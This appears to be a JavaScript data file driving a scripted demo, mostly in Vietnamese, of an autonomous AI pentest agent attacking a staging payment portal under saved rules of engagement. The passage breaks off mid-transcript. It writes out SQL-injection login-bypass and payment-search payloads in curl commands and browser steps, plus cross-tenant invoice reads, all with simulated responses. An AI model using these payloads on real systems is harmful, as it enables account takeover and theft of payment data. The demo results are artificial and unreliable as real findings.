/* ==========================================================================
   Decepticon Autonomous Web Security Agent — Workspace Data
   Aligned with "Kịch Bản Demo LLM Tấn Công Web" (app.northwindpay.com staging)
   ========================================================================== */

window.DECEPTICON_DATA = {
  engagement: {
    name: "Demo",
    target: "app.northwindpay.com",
    targetUrl: "https://app.northwindpay.com"
  },

  /* ------------------------------------------------------------------------
     PLAN TAB
     ------------------------------------------------------------------------ */
  plan: {
    initialPrompt:
      "Hãy giúp tôi lập kế hoạch đánh giá bảo mật cho https://app.northwindpay.com. Các quy tắc engagement đã lưu bao gồm cổng thông tin khách hàng (customer portal) và các API thanh toán, đồng thời loại trừ admin.northwindpay.com. Hãy sắp xếp thứ tự ưu tiên cho đợt kiểm toán tiếp theo.",
    initialReply:
      "Tôi sẽ sử dụng đúng danh sách mục tiêu và giới hạn phạm vi đã lưu sẵn trong engagement này. Chúng ta có thể cùng tinh chỉnh hướng tiếp cận, mức độ ưu tiên và các tài liệu phối hợp. Bạn muốn kế hoạch tập trung vào khu vực nào trước tiên?",
    questionCard: {
      prompt:
        "Đội Red Team nên tập trung vào khu vực nào trước? Soundwave sẽ điều chỉnh kế hoạch kiểm thử theo lựa chọn của bạn.",
      modalSubtitle:
        "Chọn hướng ưu tiên để cập nhật tài liệu Concept of Operations (conops.json).",
      options: [
        {
          id: "payments",
          label: "Payment & transaction APIs",
          desc: "Các endpoint /api/payments/search và /api/transactions xử lý dữ liệu thẻ."
        },
        {
          id: "auth",
          label: "Authentication & session handling",
          desc: "Luồng đăng nhập /api/auth/login, cơ chế cấp phát session và cookie."
        },
        {
          id: "upload",
          label: "File upload & webhooks",
          desc: "Tính năng tải tệp /upload và các webhook xử lý giao dịch bất đồng bộ."
        },
        {
          id: "static",
          label: "Static content & disclosure hygiene",
          desc: "Rà soát thông tin lộ lọt trên header, JS bundle và tài nguyên tĩnh."
        },
        {
          id: "other",
          label: "Other — tự nhập câu trả lời của bạn",
          desc: "Chỉ định một khu vực ưu tiên khác cho chiến dịch.",
          isOther: true
        }
      ]
    },
    postAnswerReply:
      "Hướng tiếp cận đã được lưu vào tài liệu lập kế hoạch bên cạnh khung Chat (`plan/conops.json`). Chúng ta có thể tiếp tục điều chỉnh kế hoạch ngay tại đây dựa trên phản hồi của bạn. Các quy tắc engagement đã lưu (`plan/roe.json`) vẫn giữ nguyên; bạn có thể chuyển sang tab **Red** để bắt đầu chiến dịch kiểm thử trong đúng phạm vi đó.",
    documents: [
      {
        id: "roe",
        filename: "roe.json",
        title: "Rules of Engagement",
        desc: "Phạm vi được phép, ranh giới loại trừ và quy tắc thực hiện engagement.",
        badge: "SAVED",
        sections: [
          {
            num: "01",
            heading: "ENGAGEMENT",
            text: "Northwind Payments — Đánh giá xâm nhập ứng dụng web bên ngoài (External Web App Penetration Test)"
          },
          {
            num: "02",
            heading: "AUTHORIZED TARGET",
            rows: [
              { key: "PRIMARY", value: "app.northwindpay.com" },
              {
                key: "IN SCOPE",
                list: [
                  "Cổng thông tin khách hàng — app.northwindpay.com",
                  "Payment API — /api/payments/*",
                  "Transaction API — /api/transactions/*",
                  "Authentication API — /api/auth/*"
                ]
              },
              {
                key: "OUT OF SCOPE",
                list: [
                  "admin.northwindpay.com (bảng điều khiển quản trị nội bộ)",
                  "Kho dữ liệu chủ thẻ trên môi trường production",
                  "Các đơn vị xử lý thanh toán bên thứ ba và hạ tầng của họ"
                ]
              }
            ]
          },
          {
            num: "03",
            heading: "AUTHORIZATION",
            rows: [
              {
                key: "AUTHENTICATED TESTING",
                value:
                  "Được phép. Đã cung cấp một tài khoản kiểm thử khách hàng tiêu chuẩn; agent đọc thông tin từ plan/credentials.json (thông tin xác thực không bao giờ xuất hiện trong tài liệu này)."
              },
              {
                key: "ACTIVE EXPLOITATION",
                value:
                  "Chỉ được phép trên bản sao staging (staging mirror). Nghiêm cấm khai thác trên hệ thống production."
              },
              {
                key: "PROHIBITED ACTIONS",
                list: [
                  "Hành động phá hoại — xóa dữ liệu, làm hỏng dữ liệu hoặc gây từ chối dịch vụ (DoS)",
                  "Tấn công phi kỹ thuật (social engineering) hoặc phishing nhân sự Northwind",
                  "Mọi hoạt động kiểm thử ngoài danh sách tài sản in-scope ở trên"
                ]
              }
            ]
          },
          {
            num: "04",
            heading: "RULES OF ENGAGEMENT",
            list: [
              "Giữ tốc độ gửi request ở mức hợp lý — không chạy kiểm thử lưu lượng lớn / stress / DoS.",
              "Dừng và thông báo ngay lập tức (halt-and-notify) nếu phát hiện bất kỳ tác động bất thường nào lên production.",
              "Dữ liệu chủ thẻ được xử lý theo chuẩn PCI-DSS: che mờ (mask) trong toàn bộ bằng chứng, không bao giờ trích xuất ra ngoài.",
              "Mọi phát hiện (finding) đều phải được kiểm tra lại bằng đối chứng âm (negative control) trước khi đưa vào báo cáo (cổng kiểm soát zero-false-positive)."
            ]
          },
          {
            num: "05",
            heading: "SUCCESS CRITERIA",
            list: [
              "Đánh giá đầy đủ bề mặt tấn công đã xác thực và chưa xác thực trên các API trong phạm vi.",
              "Mỗi lỗ hổng được xác nhận đều có PoC tái lập và giới hạn rõ bán kính ảnh hưởng (blast radius).",
              "Bàn giao báo cáo điều hành (Executive Summary) và báo cáo kỹ thuật (Technical Report) trước kỳ đánh giá PCI-DSS."
            ]
          },
          {
            num: "06",
            heading: "DATA HANDLING",
            text: "PCI-DSS. Mọi bằng chứng đều che PAN và secret; toàn bộ artifact của workspace chỉ lưu giữ bên trong sandbox cô lập của engagement."
          },
          {
            num: "07",
            heading: "COMPLIANCE",
            text: "PCI-DSS (đánh giá tiền kiểm toán — pre-audit assessment)."
          }
        ]
      },
      {
        id: "conops",
        filename: "conops.json",
        title: "Concept of Operations",
        desc: "Mục tiêu, hướng tiếp cận và cách phối hợp cho đợt đánh giá.",
        badge: "SAVED",
        sections: [
          {
            num: "01",
            heading: "CONCEPT OF OPERATIONS",
            text: "Kiểm thử xâm nhập ứng dụng web theo từng giai đoạn từ trinh sát (reconnaissance) đến chứng minh tác động thực tế đã xác thực, ưu tiên bề mặt thanh toán/giao dịch và xác thực được thống nhất trong bước scoping."
          },
          {
            num: "02",
            heading: "PHASES",
            list: [
              "Recon — nhận diện tech stack, liệt kê cổng thông tin + API thanh toán/giao dịch, vẽ bản đồ luồng xác thực bằng tài khoản test RoE.",
              "Threat model — xếp hạng các lớp lỗ hổng có khả năng xảy ra cao nhất trên các endpoint in-scope.",
              "Initial access — kiểm tra API xác thực và thanh toán cho lỗi injection và kiểm soát truy cập.",
              "Post-exploit — xác nhận khả năng truy cập chéo tenant / IDOR và khoanh vùng bán kính ảnh hưởng.",
              "Verify — tái kiểm thử từng phát hiện với đối chứng âm (negative control).",
              "Report — soạn thảo báo cáo điều hành và báo cáo kỹ thuật."
            ]
          },
          {
            num: "03",
            heading: "PRIORITY FOCUS",
            dynamicPriority: true,
            list: [
              "Payment & transaction APIs (/api/payments/*, /api/transactions/*)",
              "Authentication & session handling (/api/auth/login, session cookies)"
            ]
          },
          {
            num: "04",
            heading: "TOOLING POSTURE",
            text: "Kiểm thử web có xác thực từ sandbox cô lập của engagement; khai thác chủ động chỉ giới hạn trên bản sao staging."
          }
        ]
      },
      {
        id: "deconfliction",
        filename: "deconfliction.json",
        title: "Deconfliction Plan",
        desc: "Kế hoạch phối hợp để phân biệt hoạt động kiểm thử với sự cố thực tế.",
        badge: "SAVED",
        sections: [
          {
            num: "01",
            heading: "DECONFLICTION",
            text: "Đảm bảo hoạt động kiểm thử không gây gián đoạn production và mọi cảnh báo bảo mật phát sinh đều được phân loại đúng là hoạt động được cấp phép, không phải sự cố tấn công thật."
          },
          {
            num: "02",
            heading: "OPERATING CONSTRAINTS",
            list: [
              "Duy trì một đầu mối liên hệ duy nhất (single operator PoC) cho toàn bộ engagement.",
              "Kiểm soát tốc độ request hợp lý; không chạy quét song song cường độ cao.",
              "Dừng ngay và thông báo nếu có dấu hiệu ảnh hưởng đến production hoặc lộ dữ liệu ngoài dự kiến."
            ]
          },
          {
            num: "03",
            heading: "INCIDENT HANDLING",
            text: "Nếu đội phòng thủ (Blue Team / SOC) gắn cờ hoạt động bất thường, đối chiếu ngay với mã tham chiếu RoE; tạm dừng kiểm thử cho đến khi hoàn tất deconfliction."
          },
          {
            num: "04",
            heading: "DATA HANDLING",
            text: "Tuân thủ PCI-DSS với mọi dữ liệu thẻ bắt gặp — che mờ ngay tại thời điểm ghi nhận, tuyệt đối không lưu ngoài sandbox."
          }
        ]
      }
    ]
  },

  /* ------------------------------------------------------------------------
     RED TAB — 9-Step Live Agent Execution (~85–95s unhurried pacing for video)
     ------------------------------------------------------------------------ */
  redSteps: [
    {
      id: "step-1",
      time: "7:31 AM",
      prePhases: [
        { label: "Thinking…", ms: 2000 },
        { label: "Updating the plan…", ms: 2400 }
      ],
      postDelayMs: 1400,
      text: "Đã nạp các quy tắc engagement cho <code>app.northwindpay.com</code>. Thiết lập kế hoạch tác chiến (OPPLAN) trước tiên — gồm 4 mục tiêu đi từ trinh sát đến xác minh không dương tính giả (zero-false-positive) và xuất báo cáo — sau đó triển khai lần lượt theo thứ tự.",
      toolGroup: {
        summary: "Updated plan 5 times",
        items: [
          { verb: "Create objective", arg: "OBJ-001 · Recon: fingerprint stack & map APIs", action: "opplan", target: "OBJ-001" },
          { verb: "Create objective", arg: "OBJ-002 · Initial Access: exploit auth & payment APIs", action: "opplan", target: "OBJ-002" },
          { verb: "Create objective", arg: "OBJ-003 · Post-Exploit: cross-tenant access on /invoices/{id}", action: "opplan", target: "OBJ-003" },
          { verb: "Create objective", arg: "OBJ-004 · Verify (zero-FP gate) & generate reports", action: "opplan", target: "OBJ-004" },
          { verb: "Finalize plan", arg: "plan/opplan.json (4 objectives locked)", action: "opplan", target: null }
        ]
      },
      syncState: {
        objectivesCount: 4,
        objStatuses: { "OBJ-001": "pending", "OBJ-002": "pending", "OBJ-003": "pending", "OBJ-004": "pending" },
        specialistsDone: 0,
        terminalPhase: 0,
        findingsCount: 0
      }
    },
    {
      id: "step-2",
      time: "7:40 AM",
      prePhases: [
        { label: "Updating the plan…", ms: 1600 },
        { label: "Dispatching Recon specialist…", ms: 1600 }
      ],
      specialistRunMs: 6400,
      liveTerminal: {
        prompt: "recon@decepticon-sandbox$ ",
        cmd: "curl -s https://app.northwindpay.com/openapi.json | jq '.paths | keys'",
        output: "[\n  \"/api/auth/login\",\n  \"/api/payments/search\",\n  \"/api/transactions/{id}\",\n  \"/invoices/{id}\",\n  \"/upload\"\n]\n# Server: nginx/1.21.6 · X-Powered-By: Express · Missing HttpOnly/Secure"
      },
      postDelayMs: 1200,
      text: "Kế hoạch đã chốt. Chuyển <strong>OBJ-001</strong> sang trạng thái <code>in-progress</code> và khởi chạy specialist trinh sát trên <code>app.northwindpay.com</code> — nhận diện tech stack và liệt kê các API đăng nhập, thanh toán và hóa đơn.",
      toolGroup: {
        summary: "Updated plan 1 time",
        items: [
          { verb: "Update objective", arg: "OBJ-001 → in-progress", action: "opplan", target: "OBJ-001" }
        ]
      },
      specialistCard: {
        id: "recon",
        groupLabel: "Ran 1 specialist",
        title: "Trinh sát cổng portal + API thanh toán/hóa đơn",
        roleLabel: "Recon",
        duration: "2m 48s",
        runningSummary: "Đang thăm dò header HTTP, trích xuất openapi.json và nhận diện tech stack…",
        summary: "Đã ghi nhận target model. Thiếu cờ cookie bảo mật; tham số login và search có dấu hiệu chung một SQL sink."
      },
      syncState: {
        objectivesCount: 4,
        objStatuses: { "OBJ-001": "in-progress", "OBJ-002": "pending", "OBJ-003": "pending", "OBJ-004": "pending" },
        specialistsDone: 1,
        terminalPhase: 1,
        findingsCount: 0
      }
    },
    {
      id: "step-3",
      time: "7:45 AM",
      prePhases: [
        { label: "Analyzing recon findings…", ms: 2000 },
        { label: "Writing plan/threat-model.md…", ms: 1900 }
      ],
      postDelayMs: 1300,
      text: "Trinh sát hoàn tất: <code>nginx/1.21.6</code> đứng trước ứng dụng Express/Node chạy trên MySQL; đã liệt kê <code>/api/auth/login</code>, <code>GET /api/payments/search</code> và <code>GET /invoices/{id}</code>, đồng thời session cookie thiếu cờ <code>Secure/HttpOnly</code>. Đóng <strong>OBJ-001</strong> — chuyển dữ liệu fingerprint này thành mô hình mối đe dọa trước khi khai thác.",
      toolGroup: {
        summary: "Wrote 1 file · Updated plan 1 time",
        items: [
          { verb: "Update objective", arg: "OBJ-001 → completed", action: "opplan", target: "OBJ-001" },
          { verb: "Write", arg: "plan/threat-model.md", action: "file", target: "plan/threat-model.md" }
        ]
      },
      syncState: {
        objectivesCount: 4,
        objStatuses: { "OBJ-001": "completed", "OBJ-002": "pending", "OBJ-003": "pending", "OBJ-004": "pending" },
        specialistsDone: 1,
        terminalPhase: 1,
        findingsCount: 0
      }
    },
    {
      id: "step-4",
      time: "7:49 AM",
      prePhases: [
        { label: "Thinking…", ms: 1800 },
        { label: "Dispatching Exploit specialist…", ms: 1700 }
      ],
      specialistRunMs: 7200,
      liveTerminal: {
        prompt: "exploit@decepticon-sandbox$ ",
        cmd: "curl -i -s -X POST https://app.northwindpay.com/api/auth/login -d '{\"username\":\"'\"'\"' OR '\"'\"'1'\"'\"'='\"'\"'1'\"'\"' -- \",\"password\":\"z\"}'",
        output: "HTTP/1.1 200 OK\n{\"user\":\"a.rivera@northwindpay.com\",\"role\":\"owner\",\"token\":\"eyJhbGci...redacted\"}\n# Payment search tautology returned 4812 rows"
      },
      postDelayMs: 1300,
      text: "Đã viết xong mô hình mối đe dọa — SQL injection trên sink dùng chung giữa đăng nhập và tìm kiếm là đường dẫn <strong>CRITICAL</strong>. Chuyển <strong>OBJ-002</strong> sang <code>in-progress</code> và điều phối agent Exploit tấn công các API xác thực và thanh toán.",
      toolGroup: {
        summary: "Updated plan 1 time",
        items: [
          { verb: "Update objective", arg: "OBJ-002 · Initial Access → in-progress", action: "opplan", target: "OBJ-002" }
        ]
      },
      specialistCard: {
        id: "exploit",
        groupLabel: "Ran 1 specialist",
        title: "Khai thác auth + payment APIs (ưu tiên SQLi)",
        roleLabel: "Exploit",
        duration: "8m 32s",
        runningSummary: "Đang kiểm thử payload SQLi trên /api/auth/login và tái lập bằng trình duyệt…",
        summary: "Đã ghi nhận SQLi đăng nhập (owner: a.rivera@northwindpay.com) kèm diff vá lỗi. Chuyển kiểm thử chéo tenant sang post-exploit."
      },
      syncState: {
        objectivesCount: 4,
        objStatuses: { "OBJ-001": "completed", "OBJ-002": "in-progress", "OBJ-003": "pending", "OBJ-004": "pending" },
        specialistsDone: 2,
        terminalPhase: 2,
        findingsCount: 2
      }
    },
    {
      id: "step-5",
      time: "7:54 AM",
      prePhases: [
        { label: "Updating the plan…", ms: 1600 },
        { label: "Dispatching Post exploit specialist…", ms: 1600 }
      ],
      specialistRunMs: 6200,
      liveTerminal: {
        prompt: "postex@decepticon-sandbox$ ",
        cmd: "curl -s -b \"$SESSION\" https://app.northwindpay.com/invoices/10428 | jq '{id,tenant,customer,amount}'",
        output: "{\n  \"id\": 10428,\n  \"tenant\": \"meridian-eu\",\n  \"customer\": \"J. Kowalski\",\n  \"amount\": \"$842.00\"\n}\n# Cross-tenant read confirmed. Stopped at PoC."
      },
      postDelayMs: 1200,
      text: "Đã xác nhận lỗ hổng nghiêm trọng <strong>SQL Injection tại màn hình đăng nhập</strong> — payload tautology tạo ra phiên <code>role:owner</code> (<code>a.rivera@northwindpay.com</code>) mà không cần mật khẩu. Hoàn tất <strong>OBJ-002</strong>; chuyển <strong>OBJ-003</strong> sang <code>in-progress</code> và bàn giao cho post-exploitation kiểm thử truy cập chéo tenant trên API hóa đơn đã xác thực.",
      toolGroup: {
        summary: "Updated plan 2 times",
        items: [
          { verb: "Update objective", arg: "OBJ-002 → completed", action: "opplan", target: "OBJ-002" },
          { verb: "Update objective", arg: "OBJ-003 · Post-Exploit → in-progress", action: "opplan", target: "OBJ-003" }
        ]
      },
      specialistCard: {
        id: "post-exploit",
        groupLabel: "Ran 1 specialist",
        title: "Khai thác vượt quyền chéo tenant trên /invoices/{id}",
        roleLabel: "Post exploit",
        duration: "4m 0s",
        runningSummary: "Đang so sánh phản hồi giữa /invoices/10429 và /invoices/10428…",
        summary: "Xác nhận đọc chéo tenant (meridian-eu · J. Kowalski · $842.00). Dừng tại PoC, không kéo dữ liệu hàng loạt."
      },
      syncState: {
        objectivesCount: 4,
        objStatuses: { "OBJ-001": "completed", "OBJ-002": "completed", "OBJ-003": "in-progress", "OBJ-004": "pending" },
        specialistsDone: 3,
        terminalPhase: 3,
        findingsCount: 6
      }
    },
    {
      id: "step-6",
      time: "8:00 AM",
      prePhases: [
        { label: "Running zero-false-positive gate…", ms: 2000 },
        { label: "Dispatching Verifier specialist…", ms: 1600 }
      ],
      specialistRunMs: 6400,
      liveTerminal: {
        prompt: "verifier@decepticon-sandbox$ ",
        cmd: "for id in 10429 10428 00000; do curl -s -b \"$SESSION\" -o /dev/null -w \"%{http_code} \" https://app.northwindpay.com/invoices/$id; done; curl -s -o /dev/null -w \"%{http_code}\" https://app.northwindpay.com/invoices/10428",
        output: "200 200 404 401\n# Negative controls passed: FIND-001 (303 vs 401) · FIND-006 (200 200 404 401)"
      },
      postDelayMs: 1200,
      text: "Đã có quyền truy cập ban đầu cộng thêm bằng chứng đọc chéo hóa đơn giữa các tenant. Hoàn tất <strong>OBJ-003</strong>; chuyển <strong>OBJ-004</strong> sang <code>in-progress</code>. Không phát hiện nào được phép vào báo cáo khi chưa kiểm chứng — chạy cổng <strong>zero-false-positive</strong> để tái kiểm thử từng phát hiện với đối chứng âm (negative control).",
      toolGroup: {
        summary: "Updated plan 2 times",
        items: [
          { verb: "Update objective", arg: "OBJ-003 · Post-Exploit → completed", action: "opplan", target: "OBJ-003" },
          { verb: "Update objective", arg: "OBJ-004 · Verify all findings (zero-FP gate) → in-progress", action: "opplan", target: "OBJ-004" }
        ]
      },
      specialistCard: {
        id: "verifier",
        groupLabel: "Ran 1 specialist",
        title: "Tái xác thực từng phát hiện bằng đối chứng âm",
        roleLabel: "Verifier",
        duration: "3m 0s",
        runningSummary: "Đang chạy đối chứng âm độc lập cho FIND-001 và FIND-006…",
        summary: "Cả hai phát hiện trọng yếu đều tái lập đúng so với đối chứng âm — không có dương tính giả. Đủ điều kiện đưa vào báo cáo."
      },
      syncState: {
        objectivesCount: 4,
        objStatuses: { "OBJ-001": "completed", "OBJ-002": "completed", "OBJ-003": "completed", "OBJ-004": "in-progress" },
        specialistsDone: 4,
        terminalPhase: 4,
        findingsCount: 16
      }
    },
    {
      id: "step-7",
      time: "8:06 AM",
      prePhases: [
        { label: "Synthesizing executive impact…", ms: 1900 },
        { label: "Writing report/executive-summary.md…", ms: 1700 }
      ],
      postDelayMs: 1100,
      text: "Toàn bộ phát hiện đã được xác minh qua đối chứng âm. Đang soạn thảo bộ tài liệu bàn giao — báo cáo tóm tắt điều hành (Executive Summary) trước, sau đó là báo cáo kỹ thuật chi tiết.",
      toolGroup: null,
      singleTool: { verb: "Write", arg: "report/executive-summary.md", action: "report", target: "executive" },
      syncState: {
        objectivesCount: 4,
        objStatuses: { "OBJ-001": "completed", "OBJ-002": "completed", "OBJ-003": "completed", "OBJ-004": "in-progress" },
        specialistsDone: 4,
        terminalPhase: 4,
        findingsCount: 16
      }
    },
    {
      id: "step-8",
      time: "8:09 AM",
      prePhases: [
        { label: "Writing report/technical-report.md…", ms: 2200 }
      ],
      postDelayMs: 1100,
      text: "Hoàn thành Executive Summary. Đang viết báo cáo kỹ thuật — kèm bằng chứng cho từng phát hiện, chuỗi tấn công và khuyến nghị khắc phục.",
      toolGroup: null,
      singleTool: { verb: "Write", arg: "report/technical-report.md", action: "report", target: "technical" },
      syncState: {
        objectivesCount: 4,
        objStatuses: { "OBJ-001": "completed", "OBJ-002": "completed", "OBJ-003": "completed", "OBJ-004": "in-progress" },
        specialistsDone: 4,
        terminalPhase: 4,
        findingsCount: 16
      }
    },
    {
      id: "step-9",
      time: "8:12 AM",
      prePhases: [
        { label: "Finalizing engagement…", ms: 1600 }
      ],
      postDelayMs: 600,
      textHtml:
        "Chiến dịch hoàn tất trên <code>app.northwindpay.com</code>. Toàn bộ 4 mục tiêu đã đóng. Tổng cộng <strong>16 phát hiện</strong> — <strong>2 Critical</strong> (SQLi bypass đăng nhập, unrestricted-upload RCE), <strong>3 High</strong>, <strong>4 Medium</strong>, <strong>3 Low</strong>, <strong>4 Informational</strong> — mỗi phát hiện đều đã xác minh và ghi vào báo cáo. Bạn có thể xem lại <button type=\"button\" class=\"inline-action-link\" data-inline-action=\"opplan\">⊞ operation plan</button> và cả hai báo cáo trong khung bên phải.",
      toolGroup: null,
      syncState: {
        objectivesCount: 4,
        objStatuses: { "OBJ-001": "completed", "OBJ-002": "completed", "OBJ-003": "completed", "OBJ-004": "completed" },
        specialistsDone: 4,
        terminalPhase: 4,
        findingsCount: 16
      }
    }
  ],

  /* ------------------------------------------------------------------------
     OPPLAN OBJECTIVES (OBJ-001 -> OBJ-004)
     ------------------------------------------------------------------------ */
  opplan: [
    {
      id: "OBJ-001",
      shortLabel: "Recon",
      phase: "Recon",
      status: "Completed",
      priority: "P1",
      opsec: "Moderate",
      title: "Recon: fingerprint the portal web stack & enumerate the payment/transaction APIs",
      objective:
        "Thiết lập bức tranh chính xác về app.northwindpay.com trước khi thực hiện kiểm thử chủ động — nhận diện web/server stack, bề mặt portal đã xác thực và các API thanh toán + giao dịch sẽ là trọng tâm khai thác. Ưu tiên thu thập thụ động trước, sau đó crawl nhẹ bằng tài khoản test trong RoE; không khai thác trong mục tiêu này.",
      attck: ["T1595.002", "T1592.004", "T1590", "T1589.002"],
      acceptance: [
        "Ghi nhận fingerprint dịch vụ và tech stack (web server, framework, TLS, WAF/CDN).",
        "Vẽ bản đồ luồng xác thực — /login, POST /api/auth/login, cách xử lý session/cookie.",
        "Liệt kê đầy đủ endpoint thanh toán và giao dịch (/api/payments/search, /api/transactions/{id}, /invoices/{id})."
      ],
      opsecNotes: "Giới hạn tốc độ request ≤ 5 req/giây; tránh quét thư mục ồn ào trên bản sao staging.",
      concessions: "Không yêu cầu ngoại lệ (concession) ngoài tài khoản kiểm thử khách hàng tiêu chuẩn đã cấp.",
      relationships: "Cung cấp đầu vào recon/target-model.json cho OBJ-002 (Initial access)."
    },
    {
      id: "OBJ-002",
      shortLabel: "Initial",
      phase: "Initial access",
      status: "Completed",
      priority: "P2",
      opsec: "Elevated",
      title: "Initial Access: exploit the public-facing payment & auth APIs",
      objective:
        "Kiểm chứng và khai thác có kiểm soát các điểm yếu injection và kiểm soát truy cập trên API xác thực (/api/auth/login), tìm kiếm thanh toán (/api/payments/search) và tải tệp (/upload). Mục tiêu dừng ở bằng chứng PoC rõ ràng.",
      attck: ["T1190", "T1078.001", "T1212"],
      acceptance: [
        "Xác nhận SQL injection tại /api/auth/login và chứng minh tác động auth-bypass bằng phiên role:owner (a.rivera@northwindpay.com).",
        "Xác nhận lỗ hổng unrestricted file upload tại POST /upload dẫn đến RCE trên host staging.",
        "Ghi nhận kết quả đối chứng âm (tài khoản không tồn tại trả 401)."
      ],
      opsecNotes: "Chỉ chạy payload tối thiểu, không đọc hay xuất bảng dữ liệu chủ thẻ thật.",
      concessions: "Đã giới hạn khai thác chỉ trên staging mirror theo mục 03 của RoE.",
      relationships: "Phụ thuộc vào OBJ-001. Mở khóa phiên đặc quyền để chạy OBJ-003 (Post exploit)."
    },
    {
      id: "OBJ-003",
      shortLabel: "Post-ex",
      phase: "Post exploit",
      status: "Completed",
      priority: "P3",
      opsec: "Elevated",
      title: "Post-Exploit: cross-tenant access-control abuse & payment-data reach",
      objective:
        "Sử dụng phiên đã xác thực để đánh giá khả năng đọc dữ liệu chéo tenant trên GET /invoices/{id} và xác định bán kính ảnh hưởng (blast radius) tối đa đối với dữ liệu hóa đơn và thẻ (4 số cuối).",
      attck: ["T1078.001", "T1213", "T1530"],
      acceptance: [
        "So sánh hóa đơn thuộc tenant kiểm thử (10429 · harborline-test) và hóa đơn chéo tenant (10428 · meridian-eu).",
        "Xác nhận mã không tồn tại trả 404 và request không cookie trả 401.",
        "Dừng ngay ở bước chứng minh, không thực hiện bulk pull."
      ],
      opsecNotes: "Che mờ toàn bộ thông tin PII và 4 số cuối thẻ trong mọi tệp bằng chứng.",
      concessions: "Chỉ truy vấn đúng 2 hóa đơn liền kề để chứng minh cơ chế kiểm soát truy cập bị hỏng.",
      relationships: "Phụ thuộc vào OBJ-002. Bàn giao bằng chứng cho OBJ-004 (Verifier)."
    },
    {
      id: "OBJ-004",
      shortLabel: "Report",
      phase: "Exfiltration",
      status: "Completed",
      priority: "P4",
      opsec: "Moderate",
      title: "Verify all findings (zero-false-positive gate) and produce the final report",
      objective:
        "Chạy cổng kiểm soát chất lượng zero-false-positive bằng cách tái lập mọi phát hiện trọng yếu kèm đối chứng âm (negative control), sau đó biên soạn báo cáo Executive Summary và Technical Report hoàn chỉnh.",
      attck: ["T1041"],
      acceptance: [
        "100% phát hiện Critical/High/Medium xác nhận đều có kết quả negative control hợp lệ.",
        "Xuất report/executive-summary.md và report/technical-report.md theo đúng cấu trúc PCI-DSS pre-audit."
      ],
      opsecNotes: "Toàn bộ bằng chứng được ẩn danh hóa trước khi lưu vào thư mục report/.",
      concessions: "Không có trích xuất dữ liệu thực (exfiltration) ngoài bằng chứng tối thiểu đã che.",
      relationships: "Phụ thuộc vào OBJ-001, OBJ-002, OBJ-003. Đóng toàn bộ engagement."
    }
  ],

  /* ------------------------------------------------------------------------
     SPECIALISTS (4) — Roster + Detailed Transcripts + Inline Expandable HTTP
     ------------------------------------------------------------------------ */
  specialists: [
    {
      id: "recon",
      name: "Recon",
      avatar: "bot",
      duration: "3m",
      fullDuration: "2m 48s",
      status: "done",
      preview: "Đã ghi nhận target model. Thiếu cờ cookie bảo mật; trích xuất openapi.json…",
      task: "Trinh sát cổng portal + API thanh toán/hóa đơn",
      taskTime: "7:42 AM",
      messages: [
        {
          time: "7:42 AM",
          text: "Bắt đầu kiểm tra header HTTP, công nghệ máy chủ và trích xuất đặc tả OpenAPI trong phạm vi được phép của <code>app.northwindpay.com</code>.",
          tools: {
            summary: "Wrote 1 file · Ran 1 command · Used 1 other tool",
            items: [
              { verb: "Http probe", arg: "https://app.northwindpay.com (200 OK · nginx/1.21.6)", session: "recon" },
              { verb: "Run", arg: "curl -s https://app.northwindpay.com/openapi.json | jq '.paths | keys'", session: "recon" },
              { verb: "Write", arg: "recon/target-model.json", file: "recon/target-model.json" }
            ]
          }
        },
        {
          time: "7:43 AM",
          text: "Đã xác định stack <code>nginx/1.21.6</code> + Express/Node + MySQL. Cookie phiên <code>np_session</code> không có cờ <code>HttpOnly</code> và <code>Secure</code>. Đã lưu bản đồ endpoint vào <code>recon/target-model.json</code>."
        }
      ]
    },
    {
      id: "exploit",
      name: "Exploit",
      avatar: "star",
      duration: "9m",
      fullDuration: "8m 32s",
      status: "done",
      preview: "Đã ghi nhận SQLi đăng nhập (owner: a.rivera@northwindpay.com) kèm diff vá lỗi…",
      task: "Khai thác auth + payment APIs (ưu tiên SQLi)",
      taskTime: "7:51 AM",
      messages: [
        {
          time: "7:51 AM",
          text: "Đang đọc mô hình mục tiêu từ Recon để chọn các SQL sink, sau đó kiểm thử tham số đăng nhập.",
          tools: {
            summary: "Read 1 file",
            items: [
              { verb: "Read", arg: "recon/target-model.json", file: "recon/target-model.json" }
            ]
          }
        },
        {
          time: "7:51 AM",
          text: "Trường <code>username</code> trả lỗi SQL khi chèn dấu nháy đơn — đang kiểm thử payload tautology và kiểm tra lại cùng sink đó trên <code>/api/payments/search</code>.",
          tools: {
            summary: "Ran 3 commands · Used 1 other tool",
            inlineHttp: [
              {
                id: "http-sqli-login",
                method: "POST",
                url: "https://app.northwindpay.com/api/auth/login",
                status: "200 OK",
                request: "POST /api/auth/login HTTP/1.1\nHost: app.northwindpay.com\nContent-Type: application/json\n\n{\n  \"username\": \"' OR '1'='1' -- \",\n  \"password\": \"z\"\n}",
                response: "HTTP/1.1 200 OK\nSet-Cookie: np_session=eyJyb2xlIjoib3duZXIifQ.redacted; Path=/\nContent-Type: application/json\n\n{\n  \"user\": \"a.rivera@northwindpay.com\",\n  \"role\": \"owner\",\n  \"tenant\": \"northwind-core\",\n  \"jwt\": \"eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9...redacted\"\n}"
              }
            ],
            items: [
              { verb: "Run", arg: "curl -s -X POST https://app.northwindpay.com/api/auth/login -d '{\"username\":\"\\'\",\"password\":\"x\"}'", session: "exploit" },
              { verb: "Run", arg: "curl -i -s -X POST https://app.northwindpay.com/api/auth/login -d '{\"username\":\"\\' OR \\'1\\'=\\'1\\' -- \",\"password\":\"z\"}'", session: "exploit" },
              { verb: "Run", arg: "curl -s -b \"$SESSION\" \"https://app.northwindpay.com/api/payments/search?q=' OR '1'='1' -- \"", session: "exploit" }
            ]
          }
        },
        {
          time: "7:52 AM",
          text: "4812 dòng dữ liệu trả về từ payload tautology mà bảng không hề khớp điều kiện nghiệp vụ; phiên giả mạo của <code>a.rivera@northwindpay.com</code> (<code>owner</code>) truy cập được cả API tìm kiếm thanh toán và hóa đơn. Đang tái lập lại bypass trong trình duyệt để lưu vết trực quan.",
          tools: {
            summary: "Wrote 1 file · Edited 1 file · Used browser 4 times",
            items: [
              { verb: "Browser navigate", arg: "https://app.northwindpay.com/login", session: "exploit", view: "browser" },
              { verb: "Browser fill", arg: "input[name='username'] ← ' OR '1'='1' -- ", session: "exploit", view: "browser" },
              { verb: "Browser click", arg: "button[type='submit']", session: "exploit", view: "browser" },
              { verb: "Browser screenshot", arg: "evidence/find-001-owner-session.png", session: "exploit", view: "browser" },
